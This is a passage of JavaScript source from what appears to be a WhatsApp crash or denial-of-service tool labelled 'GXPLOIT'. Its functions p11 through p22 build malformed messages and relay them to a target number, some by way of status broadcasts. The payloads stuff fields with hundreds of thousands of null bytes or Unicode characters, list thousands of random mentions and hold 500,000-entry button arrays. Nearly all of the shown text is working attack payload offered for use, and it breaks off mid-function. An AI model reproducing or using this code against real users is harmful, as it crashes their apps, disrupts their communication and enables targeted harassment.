                        isForwarded: true,
                        forwardingScore: 999,
                        businessMessageForwardInfo: {
                            businessOwnerJid: target,
                        },
                    },
                    body: {
                        text: "GXPLOIT",
                    },
                    nativeFlowMessage: {
                        buttons: [{
                                name: "single_select",
                                buttonParamsJson: "\u0000".repeat(7000),
                            },
                            {
                                name: "call_permission_request",
                                buttonParamsJson: "\u0000".repeat(1000000),
                            },
                            {
                                name: "mpm",
                                buttonParamsJson: "\u0000".repeat(7000),
                            },
                            {
                                name: "mpm",
                                buttonParamsJson: "\u0000".repeat(7000),
                            },

                        ],
                    },
                },
            },
        },
    };

    await sock.relayMessage(target, message, {
        participant: { jid: target },
    });
}

async function p11(sock, target) {
    let msg = generateWAMessageFromContent(target, {
        interactiveResponseMessage: {
            body: {
                text: "GXPLOIT",
                format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
                name: "address_message",
                paramsJson: `{\"values\":{\"in_pin_code\":\"999999\",\"building_name\":\"saosinx\",\"landmark_area\":\"X\",\"address\":\"AGLER\",\"tower_number\":\"AGLER\",\"city\":\"@null\",\"name\":\"d7y\",\"phone_number\":\"999999999999\",\"house_number\":\"xxx\",\"floor_number\":\"xxx\",\"state\":\"X${"\u0000".repeat(900000)}\"}}`,
                version: 3
            }
        }
    }, { userJid: target });

    await sock.relayMessage(target, msg.message, {
        participant: { jid: target },
        messageId: msg.key.id
    })
}

async function p12(sock, target) {
    let nanz = generateWAMessageFromContent(
        target, {
            imageMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/598799587_1007391428289008_8291851315917551033_n.enc?ccb=11-4&oh=01_Q5Aa4QEecQfG2xN6_RkPXn8UtCa0fmWNTyXDBfEqsuHnx6NvRQ&oe=6A1BB373&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/jpeg",
                fileSha256: "qFarb5UsIY5yngQKA6MylUxShVLYgna4T0huGHDOMrw=",
                caption: "GXPLOIT",
                fileLength: "149502",
                height: 1397,
                width: 1126,
                mediaKey: "5nwlQgrmasYJIgmOkI6pgZlpRCZ7Qqx04G7lMoh4SRM=",
                fileEncSha256: "XM2q+iwypSX8r4TLT+dd/oB9R2iLGuSw+nIKP9EdnSw=",
                directPath: "/v/t62.7118-24/598799587_1007391428289008_8291851315917551033_n.enc?ccb=11-4&oh=01_Q5Aa4QEecQfG2xN6_RkPXn8UtCa0fmWNTyXDBfEqsuHnx6NvRQ&oe=6A1BB373&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1777621571",
                jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEMAQwMBIgACEQEDEQH/xAAvAAEAAwEBAQAAAAAAAAAAAAAAAQIDBAUGAQEBAQEAAAAAAAAAAAAAAAAAAQID/9oADAMBAAIQAxAAAAD58BctFpKNM0lAdfIt7o4ra13UxyjrwxAZxaaC952s5u7OkdlvHY37Dy0ZDpmyosqAISAAAEAB/8QAJxAAAgECBQMEAwAAAAAAAAAAAQIAAxEEEiAhMRATMhQiQVEVMFP/2gAIAQEAAT8A/X23sDlMNOoNypnbfb2mGk4NipnaqZb5TooFKd3aDGEArlBEOMbKQBGxzMqgoNocWTyonrG2EqqNiDzpVSxsIQX2C8cQqy8qdARjaBVHLQso4X4mdkGxsSIKrhg19xPXMLB0DCCvganlTsYMLg6ng8/G0/6zf76U6JexBEIJ3NNYadgTkWOCaY9qgTiAkcGCvVA8z1DFYXb7mZvuBj020nUYPnQTB0M//8QAIxEBAAIAAwkBAAAAAAAAAAAAAQACERNBEBIgITAxUVNxkv/aAAgBAgEBPwDhHBxm/bzG9jWNlOe0iVe4MyqaNq/GZT77fk6f/8QAIBEAAQMDBQEAAAAAAAAAAAAAAQACERASUQMTMFKRkv/aAAgBAwEBPwBQVFWm0ytx+UHvIReSINTS9/b0Sr3Y0/nj/9k=",
                contextInfo: {
                    pairedMediaType: "NOT_PAIRED_MEDIA",
                    isQuestion: true,
                    isGroupStatus: true
                },
                scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
                scanLengths: [
                    2899999999999999077,
                    1799999999999998555,
                    7699999999999999148,
                    1069999999999999164
                ],
                midQualityFileSha256: "Gt6RODauIu1fIwGhRg1TeEIkeguwn+ylFauogg+pQOk="
            }
        }, { participant: { jid: target }}
    );

    await sock.relayMessage(
        "status@broadcast",
        nanz.message, {
            statusJidList: [target],
            messageId: nanz.key.id,
            additionalNodes: [{
                tag: "meta",
                attrs: {},
                content: [{
                    tag: "mentioned_users",
                    attrs: {},
                    content: [{
                        tag: "to",
                        attrs: { jid: target },
                        content: undefined
                    }]
                }]
            }]
        }
    );

    await sock.relayMessage(
        target, {
            groupStatusMessageV2: {
                message: {
                    interactiveResponseMessage: {
                        body: {
                            text: "GXPLOIT",
                            format: "DEFAULT"
                        },
                        nativeFlowResponseMessage: {
                            name: "call_permissiom_request",
                            paramsJson: "\u0010".repeat(1045000),
                            version: 3
                        },
                        contextInfo: {
                            mentionedJid: [
                                "0@s.whatsapp.net",
                                ...Array.from({ length: 2000 }, () =>
                                    1 + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                                )
                            ],
                            conversionPointSource: "call_permissiom_request"
                        }
                    }
                }
            }
        }, { participant: { jid: target }}
    );
}

async function p13(sock, target) {
    const msg = generateWAMessageFromContent(target, {
        locationMessage: {
            name: "(GXPLOIT)" + "𑇂𑆵𑆴𑆿𑆿".repeat(15000),
            address: "𑇂𑆵𒆙𑆿𒐫𑆿".repeat(15000)
        }
    }, {});

    await sock.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined
                }]
            }]
        }]
    });
}

async function p14(sock, target) {
    let msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: { title: messageText, hasMediaAttachment: false },
                    body: { text: "\0" },
                    nativeFlowMessage: { buttons: "\0".repeat(504000) }
                }
            }
        }
    };

    const msg2 = {
        groupStatusMessageV2: {
            message: {
                sendPaymentMessage: {
                    currencyCodeIso4217: null,
                    amount: null,
                    note: Array(10000000).fill('x').join('') + "\u0000".repeat(500000),
                    requestId: null,
                    receiptMessage: null,
                    contextInfo: {
                        participant: target,
                        quotedMessage: { conversation: Array(5000000).fill('{').join('') + Array(5000000).fill('}').join('') },
                        mentionedJid: Array.from({ length: 90000 }, () => `${Math.floor(Math.random() * 999999999)}@s.whatsapp.net`)
                    }
                }
            }
        }
    };

    await sock.relayMessage(target, msg, {
        participant: { jid: target }
    });
}

async function p15(sock, target) {
    await sock.relayMessage(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: { text: "Mengeluarkan Anda" },
                    footer: { text: "GXPLOIT" },
                    contextInfo: {},
                    nativeFlowMessage: {
                        buttons: [{
                            name: "booking_confirmation",
                            buttonParamsJson: JSON.stringify({
                                booking_id: "GXPLOIT",
                                status: "confirmed",
                                business_name: "GXPLOIT",
                                service_name: "GXPLOIT",
                                appointment_time: "2026-04-28T10:00:00Z",
                                customer: {
                                    name: "GXPLOIT.pdf",
                                    phone: "6666666666666666"
                                }
                            })
                        }],
                        messageParamsJson: "GXPLOIT" + "{".repeat(10000)
                    }
                }
            }
        }
    }, {});
}

async function p16(sock, target) {
    const msg = generateWAMessageFromContent(target, {
        stickerPackMessage: {
            stickerPackId: "GXPLOIT_" + Date.now(),
            name: "Mengeluarkan Anda" + "ᬼ".repeat(315000),
            publisher: "GXPLOIT",
            stickers: [{
                fileName: "No19sj6PwB2HZ6mAr8uLzPXa48=.webp",
                isAnimated: false,
                mimetype: "image/webp"
            }],
            fileLength: "9999999999",
            fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
            fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
            mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
            directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc",
            mediaKeyTimestamp: Date.now().toString(),
            stickerPackSize: "9999999999",
            stickerPackOrigin: "USER_CREATED",
            contextInfo: {
                mentionedJid: [
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 2000 }, () => 1 + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")
                ]
            }
        }
    }, {});

    await sock.relayMessage(target, msg.message, {
        participant: { jid: target }
    });
}

async function p17(sock, target) {
    const LexMsg = {
        interactiveMessage: {
            nativeFlowMessage: {
                buttons: [{
                    name: "payment_info",
                    buttonParamsJson: '{"currency":"IDR","total_amount":{"value":0,"offset":100},"reference_id":"\u0000' + Date.now() + '","type":"physical-goods","order":{"status":"pending","subtotal":{"value":0,"offset":100},"order_type":"ORDER","items":[{"name":"' + '\u0000'.repeat(7500) + '","amount":{"value":0,"offset":100},"quantity":0,"sale_amount":{"value":0,"offset":100}}]},"payment_settings":[{"type":"pix_static_code","pix_static_code":{"merchant_name":"\u0000","key":"' + '\u0000'.repeat(7500) + '","key_type":"CPF"}}],"share_payment_status":false}'
                }]
            }
        }
    };

    const Nanas = {
        viewOnceMessage: {
            message: {
                videoMessage: {
                    mimetype: "video/mp4",
                    fileLength: "17381601",
                    title: "GXPLOIT",
                    fileName: "GXPLOIT" + "ꦽ".repeat(75000),
                    fileSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    fileEncSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    mediaKey: "s4SdSzN3zwaZNv1+jcXtAQdCc8AIm879E9+CwdN8VfI2",
                    directPath: "/v/t62.7119-24/fake.enc",
                    mediaKeyTimestamp: "1767975195",
                    url: "https://mmg.whatsapp.net/d/fake.enc",
                    caption: "ꦾ".repeat(7000) + "ꦽ".repeat(7500)
                }
            }
        }
    };

    const Muda = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "GXPLOIT" + "ꦾ".repeat(7500)
                    },
                    contextInfo: {
                        stanzaId: "metawai_id",
                        forwardingScore: 999,
                        participant: target,
                        mentionedJid: Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")
                    }
                }
            }
        }
    };

    const stickers = {
        stickerMessage: {
            url: 'https://mmg.whatsapp.net/m1/v/t24/An_qcbaV8YTP-HtiB1VFAie8c-VqF4bBnMHWKN--GFd6T2GW-pQwLHQe4K4eDKCS1Fv9DZCa6RXMDsLeabNqy8RoTIekx2LtJCM-iUtOu_sdK90zdCEu1l8Wwqj3KAHrNRd1?ccb=10-5&oh=01_Q5Aa4AEbsVLrEjUg9wGPpN5mT_DeeyZp0Obyl7Cp7X5CHZ4mSA&oe=69D77DE6&_nc_sid=5e03e0&mms3=true',
            fileSha256: 'lOzzPjzVDfakRkXD9ud+N/JGUHVsmn37eqDk0UijQdA=',
            fileEncSha256: "lOzzPjzVDfakRkXD9ud+N/JGUHVsmn37eqDk0UijQdA=",
            mediaKey: Buffer.alloc(32, '').toString('base64'),
            mimetype: "image/webp",
            height: -1,
            width: 5000,
            directPath: '/m1/v/t24/An_qcbaV8YTP-HtiB1VFAie8c-VqF4bBnMHWKN--GFd6T2GW-pQwLHQe4K4eDKCS1Fv9DZCa6RXMDsLeabNqy8RoTIekx2LtJCM-iUtOu_sdK90zdCEu1l8Wwqj3KAHrNRd1?ccb=10-5&oh=01_Q5Aa4AEbsVLrEjUg9wGPpN5mT_DeeyZp0Obyl7Cp7X5CHZ4mSA&oe=69D77DE6&_nc_sid=5e03e0',
            fileLength: null,
            mediaKeyTimestamp: 1710000000,
            firstFrameLength: 999,
            firstFrameSidecar: Buffer.from([99, 88, 77, 66, 55, 44, 33, 22, 11, 0]),
            isAnimated: true,
            pngThumbnail: Buffer.from([99, 88, 77, 66, 55, 44, 33, 22, 11, 0]),
            contextInfo: {
                mentionedJid: [
                    "0@s.whatsapp.net",
                    ...Array.from({ length: 1999 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net")
                ],
                interactiveAnnotations: [{
                    polygonVertices: [
                        { x: 0.1, y: 0.1 },
                        { x: 0.9, y: 0.1 },
                        { x: 0.9, y: 0.9 },
                        { x: 0.1, y: 0.9 }
                    ],
                    location: {
                        latitude: -6.2088,
                        longitude: 106.8456,
                        name: `GXPLOIT`
                    }
                }]
            },
            stickerSentTs: 1710000000,
            isAvatar: true,
            isAiSticker: true,
            isLottie: true,
            accessibilityLabel: "\u0000".repeat(9000),
            mediaKeyDomain: null
        }
    };

    const msg = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        imageMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7118-24/613381757_981708741479682_6415817420190586389_n.enc?ccb=11-4&oh=01_Q5Aa4AGbFJc4Yn7y_Y2gO_4l-ZyX1pyKJJpcCA_a-Wra2rY9SA&oe=69E62DD0&_nc_sid=5e03e0&mms3=true",
                            mimetype: "image/jpeg",
                            caption: "GXPLOIT",
                            fileSha256: "umQsdlmP4w9dL35/1yb2Wy5x6ypLvSXUy3r7veQ/rNU=",
                            fileLength: "109951162777600",
                            height: -9999,
                            width: 9999,
                            mediaKey: "pbSAJfuBxe4QBnJO34YFyM1EX4ZABBJsmW6rhvT+5+I=",
                            fileEncSha256: "8frUJ7Tt5d1EXOSWiP/9CBdN4fP2gPV6WPE0sN/IaF4=",
                            directPath: "/v/t62.7118-24/613381757_981708741479682_6415817420190586389_n.enc?ccb=11-4&oh=01_Q5Aa4AGbFJc4Yn7y_Y2gO_4l-ZyX1pyKJJpcCA_a-Wra2rY9SA&oe=69E62DD0&_nc_sid=5e03e0",
                            mediaKeyTimestamp: "1774107894",
                            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHR0Jdi1hZV1hYjX2Xe5t7l33gsJycsOD/2c7Z////////////////CABEIAEgASAMBIgACEQEDEQH/xAAsAAACAwEBAAAAAAAAAAAAAAAABAIDBQEGAQEAAAAAAAAAAAAAAAAAAAAA/9oADAMBAAIQAxAAAADs6unZ2+aFh/SINqdLCYSpYVKXczcHeKUGr56zGNgaDMfrkKJRqNSqkK6GqjWFw2MvVwxefqbzzDetQJykmZZwN7KAS4BCYFYBYAf/xAAmEAACAgICAgICAgMAAAAAAAAAAAABAgADBBESIQUxE0EQIhVRFDJS/9oACAEBAAE/AMZx8C6BOjHNh2FYLMahbcieZzONYpT84PlOKCi0dSyxa9LqIgLgkghjKwyWWUoQBuGtQG5sd77ImGUVbmXrrqZFr22HcowL7hvWhKfFy/xj8eSiVs708XHa9SmsF+J+hL8T43589bjltDl2NzJ+RrErrMxvGog5v2ZUyceh6lj8VY+v6ldqvXLslVyyn0ejHL41kvJrX5LDt/oRG+Zi1nUutejJDfUGUciv46tciJUl+OCbWEttpyGPK4CZF6Y1YFL8pWWtvUnskyvhcnxuNv8AUFjWW7vmPWtzitCSvszyZqNhrXrgJiPwLkWFSB1C92WKyDsp7luG23ts/QQHdJQAe/crc1uCJjX/ACD9Tpx6lVdOhtTzMtv/AMBgoHuZdy3Wl1ErPFgSOopUNyrfUf5LG/d4QtSnrZldDPx69mFUotRFPcw6BShutP7N6nljuxGgx2sr5IjbleFmH1SZX4jKPtZ/DP8Adgn8SmxzumXirTim2pvUx2L5CFjvuZFyktYf9Elu7q3sJ+9zG7xqihUfrNjiQ1qw34y7DXiPm4Ce7Y3lcEelYzL8ul1DVJVMRwl6kiZALoKgd/bS0fHUR/UF1oGg7AQW2f8AZhJJjqi8eLb67/NTcXBn/8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAgEBPwBP/8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAwEBPwBP/9k=",
                            viewOnce: true,
                            scansSidecar: "ruEDZByywdU2+wxwAOMMI9TaQJp84ehIk67v1KJjC+JGXu9u7ta4fw==",
                            scanLengths: [6677, 48757, 32501, 42353],
                            midQualityFileSha256: "qjGQcaOKUiN+pMKBMxAEeONhJR5VDFsu+iGxQ1LfmNY="
                        },
                        hasMediaAttachment: null
                    },
                    body: {
                        text: "\u0000".repeat(1000)
                    },
                    contextInfo: {
                        remoteJid: "status@broadcast",
                        participant: target,
                        isBuldo: true,
                        mentionedJid: [
                            "0@s.whatsapp.net",
                            ...Array.from({ length: 1000 * 40 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")
                        ],
                        groupMentions: [],
                        entryPointConversionSource: "non_contact",
                        entryPointConversionApp: "whatsapp",
                        entryPointConversionDelaySeconds: 467593,
                        quotedMessage: {
                            documentMessage: {
                                url: "https://example.com/file.zip",
                                mimetype: "application/zip",
                                caption: "GXPLOIT",
                                fileName: "GXPLOIT",
                                fileLength: 99999,
                                vCards: true
                            }
                        }
                    },
                    nativeFlowMessage: {
                        messageParamsJson: "{".repeat(9000)
                    }
                }
            }
        }
    };

    await sock.relayMessage("status@broadcast", Nanas, {
        messageId: null,
        statusJidList: [target],
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
            }]
        }]
    });

    await sock.relayMessage("status@broadcast", Muda, {
        messageId: null,
        statusJidList: [target],
        additionalNodes: [{
            tag: "meta",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
            }]
        }]
    });

    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                extendedTextMessage: {
                    text: "\u0000".repeat(75000),
                    contextInfo: {
                        participant: target,
                        mentionedJid: [
                            "0@s.whatsapp.net",
                            ...Array.from({ length: 1950 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")
                        ]
                    }
                }
            }
        }
    }, { participant: { jid: target } });
}

async function p18(sock, target) {
    let LexzyExt = await generateWAMessageFromContent(target, {
        viewOnceMessage: {
            message: {
                messageContextInfo: {
                    messageSecret: crypto.randomBytes(32)
                },
                interactiveResponseMessage: {
                    body: {
                        text: "GXPLOIT".repeat(75000),
                        format: "DEFAULT"
                    },
                    nativeFlowResponseMessage: {
                        name: "call_permission_request",
                        paramsJson: "\u0000".repeat(9000),
                        version: 1
                    },
                    contextInfo: {
                        participant: target,
                        isForwarded: true,
                        forwardingScore: 999999,
                        forwardedNewsletterMessageInfo: {
                            newsletterName: "᬴".repeat(9000),
                            newsletterJid: "120102808090@newsletter",
                            serverMessageId: 1
                        },
                        conversionSource: "facebook_ads",
                        conversionData: "{\"fb_campaign_id\":\"99999\",\"fb_ad_id\":\"99999\"}",
                        conversionDelayMs: "99999",
                        mentionedJid: ["@s.whatsapp.net", ...Array.from({ length: 1995 }, () => `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`)]
                    }
                }
            }
        }
    }, {});

    await sock.relayMessage("status@broadcast", LexzyExt.message, {
        messageId: LexzyExt.key.id,
        statusJidList: [target],
        additionalNodes: [{
            tag: "META AI",
            attrs: {},
            content: [{
                tag: "mentioned_users",
                attrs: {},
                content: [
                    { tag: "to", attrs: { jid: target }, content: undefined }
                ]
            }]
        }]
    });

    const LexMsg = {
        interactiveMessage: {
            body: {
                text: "GXPLOIT"
            },
            nativeFlowMessage: {
                buttons: [{
                        name: "booking_status",
                        paramsJson: "\u0000".repeat(9000),
                    },
                    {
                        name: "booking_confirmation",
                        paramsJson: "\u0000".repeat(9000),
                    },
                ],
            },
        }
    };
    await sock.relayMessage(target, LexMsg, {});

    const LexMsg2 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    nativeFlowMessage: {
                        text: 'GXPLOIT',
                        footer: ',',
                        buttons: [{
                            buttonId: 'ABCDFG12345678',
                            buttonText: {
                                displayText: '\x01'.repeat(9000)
                            },
                            type: 2,
                        }],
                        headerType: 3
                    },
                }
            }
        }
    };
    await sock.relayMessage(target, LexMsg2, {});

    const Nanas = {
        viewOnceMessage: {
            message: {
                videoMessage: {
                    mimetype: "video/mp4",
                    fileLength: "17381601",
                    title: "GXPLOIT",
                    fileName: "GXPLOIT" + "ꦽ".repeat(75000),
                    fileSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    fileEncSha256: "Jch1ImUydhA2vcB5auK8Dsc1jFHRN9ykhr2x5sr3X5c=",
                    mediaKey: "s4SdSzN3zwaZNv1+jcXtAQdCc8AIm879E9+CwdN8VfI2",
                    directPath: "/v/t62.7119-24/fake.enc",
                    mediaKeyTimestamp: "1767975195",
                    url: "https://mmg.whatsapp.net/d/fake.enc",
                    caption: "ꦾ".repeat(7000) + "ꦽ".repeat(7500)
                }
            }
        }
    };
    await sock.relayMessage(target, Nanas, {});

    const Muda = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "GXPLOIT" + "ꦾ".repeat(7500)
                    },
                    contextInfo: {
                        stanzaId: "metawai_id",
                        forwardingScore: 9999,
                        participant: target,
                        mentionedJid: Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")
                    }
                }
            }
        }
    };
    await sock.relayMessage(target, Muda, {});

    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                extendedTextMessage: {
                    text: "\u0000".repeat(75000),
                    contextInfo: {
                        participant: target,
                        mentionedJid: [
                            "0@s.whatsapp.net",
                            ...Array.from({ length: 1999 }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")
                        ]
                    }
                }
            }
        }
    }, { participant: { jid: target } });
}

async function p19(sock, target) {
    const msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        imageMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0&mms3=true",
                            mimetype: "image/jpeg",
                            fileSha256: "PWTAJAHWUO0xqO802IsTrNwx8j5QN1eD+sT3gpUTWis=",
                            fileLength: "93217",
                            caption: "GXPLOIT",
                            height: 1080,
                            width: 1080,
                            mediaKey: "QOByaM/siGh1h0k1sWbG69l7wHUgSR0tyCaUaKYal/0=",
                            fileEncSha256: "AljbB1V/hf9gKsEzoeu2s+GvEa41VXy9MrKkj8Tea54=",
                            directPath: "/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0",
                            mediaKeyTimestamp: "1778142659",
                            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEMAQwMBIgACEQEDEQH/xAAxAAACAwEBAAAAAAAAAAAAAAAABQIDBAEGAQADAQEBAAAAAAAAAAAAAAABAgMEAAX/2gAMAwEAAhADEAAAAFZVLWlw00o3nRytIp7XNukVhFljGyLaGiZshrmIx0VpmuoTKj2WhPDIzdZcSFeTaj5GCX0anU+crLr3YtlJnkVbHIs0WvJZ5zqv0JAiN2+oPLsdCo5iDQvbQskAOP8A/8QAKRAAAgIBAwMDAwUAAAAAAAAAAQIAAxEEEjEFEyEQIkEyQlEVJGJjgf/aAAgBAQABPwAVDC+ftzGXaASZ21IJEtoC4wfOItLMAYaTlgDxGq2qpgpJ4InYs+BFtbA8/GIzsy4z7ROmaWu6nc8s6ZU/G4S3Q3qgVCCBLK9TUT7DDbZn3GC47s/ENrn7pUoapeOYaqxnJnSyvZIWZjWL8ibAROorSlyAKJhd3EPJml6UXoR+5yIei/3TR6a7Ru27yk3K2I2xQW/An6rYG+jwDNVd3rWfMyfzBWZoz+2oH8IxAxky4qK28yjd3PrIWPe+9kx4A5lGkazd5GzM1PSgRmnmds1sVcYI9NPqMVUjPCy+6250Ss+7MGmtIBts/wAEr2G4gTXFaqjtHkyjXvVZmJr6GXduxNbctzhwuJkyq1gFmn1Ypt3sI+vFnhZTaUs3ZmrtDEnubQR5Bh5iHEMzF4E5Mb2qB8zdXRp6bAuXM1dj2OCy49BNntBhhrQrWcfaIyKpBAmoABTH4lzE11D4xLfOnQn0EFjAY9P/xAAhEQACAQQCAgMAAAAAAAAAAAAAAQIDERIxISIQEwQyUf/aAAgBAgEBPwCOSSux1LPZm2d2jv8AqMlx2J7414jHXO14weyq8IXTIeyTRTbysyx0aSKsfZdJ8I+PTcaey6iXLsp/QpbGk/H/xAAfEQACAgIBBQAAAAAAAAAAAAAAAQIQERIxISIyQWL/2gAIAQMBAT8AMGK6Uqdtd0DM9/kdpOUoy24YxvFS8ZD5H7MJ1//Z",
                            contextInfo: {
                                pairedMediaType: "NOT_PAIRED_MEDIA",
                                isQuestion: true,
                                isGroupStatus: true
                            },
                            scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
                            scanLengths: [
                                9999999999999999999,
                                9999999999999999999,
                                9999999999999999999,
                                9999999999999999999
                            ],
                            midQualityFileSha256: "S8DxhY6+3htsmT0dCFsMkMqjoty3gkgOXAZCCft5V9U="
                        },
                        title: "GXPLOIT",
                        hasMediaAttachment: true
                    },
                    body: {
                        text: "\0"
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                        // buttons: "?".repeat(500000)
                    }
                }
            }
        }
    };
    await sock.relayMessage(target, msg, { participant: { jid: target } })
}

async function p20(sock, target) {
    const payload1 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    contextInfo: {
                        isForwarded: true,
                        forwardingScore: 999,
                        businessMessageForwardInfo: { businessOwnerJid: target }
                    },
                    body: { text: "ꦾ".repeat(19877) },
                    nativeFlowMessage: {
                        buttons: [{
                                name: "galaxy_message",
                                buttonParamsJson: JSON.stringify({
                                    icon: "DOCUMENT",
                                    flow_cta: "ꦽ".repeat(19877),
                                    flow_message_version: "3"
                                })
                            },
                            {
                                name: "cta_url",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "\u0000",
                                    url: "ꦽ".repeat(19877),
                                    merchant_url: null
                                })
                            }
                        ]
                    }
                }
            }
        }
    }

    const payload2 = {
        interactiveMessage: {
            body: { text: "X" },
            nativeFlowMessage: {
                buttons: "\u001A".repeat(500000)
            }
        }
    }

    const payload3 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc",
                            mimetype: "application/pdf",
                            fileSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                            fileLength: "999999999999999999",
                            fileName: "ꦾ".repeat(50000) + ".pdf",
                            pageCount: 999999999,
                            directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc",
                            mediaKey: "YDQMBzXkapRZjXrPVAr2CwEPIBnv6aDHHQLaEYLOPyE=",
                            mediaKeyTimestamp: "1715880173",
                            fileEncSha256: "XcTQbrJvO9ICWDBnW8710Ow4QLbygfTUYzP3l0rg0no="
                        },
                        hasMediaAttachment: true
                    },
                    body: { text: "ꦾ".repeat(30000) },
                    footer: { text: "ꦾ".repeat(30000) },
                    nativeFlowMessage: {
                        buttons: [{
                            name: "cta_url",
                            buttonParamsJson: JSON.stringify({
                                display_text: "ꦾ".repeat(50000),
                                url: "https://google.com"
                            })
                        }]
                    },
                    contextInfo: {
                        stanzaId: "MSG_" + Date.now(),
                        participant: target,
                        quotedMessage: { conversation: "ꦾ".repeat(150000) }
                    }
                }
            }
        }
    }

    await sock.relayMessage(target, payload1, { participant: { jid: target } })
    await sock.relayMessage(target, payload2, { participant: { jid: target } })
    const mp3 = await generateWAMessageFromContent(target, payload3, {})
    await sock.relayMessage(target, mp3.message, { messageId: mp3.key.id, participant: { jid: target } })
}

async function p21(sock, target) {
    return await sock.relayMessage(target, {
        "botForwardedMessage": {
            "message": {
                "richResponseMessage": {
                    "messageType": 1,
                    "submessages": [{
                        "messageType": 8,
                        "latexMetadata": {
                            "text": "\0",
                            "expressions": [{
                                "latexExpression": "\0",
                                "width": 99999999,
                            }]
                        }
                    }],
                    "contextInfo": {
                        "isForwarded": true,
                        "forwardOrigin": 4
                    }
                }
            }
        }
    })
}

async function p22(sock, target) {
    const msg = {
        interactiveMessage: {
            body: { text: "GXPLOIT." },
            nativeFlowMessage: {
                buttons: Array.from({ length: 500000 }, () => ({}))
            }
        }
    };

    await sock.relayMessage(target, {
        interactiveMessage: {
            header: {
                imageMessage: {
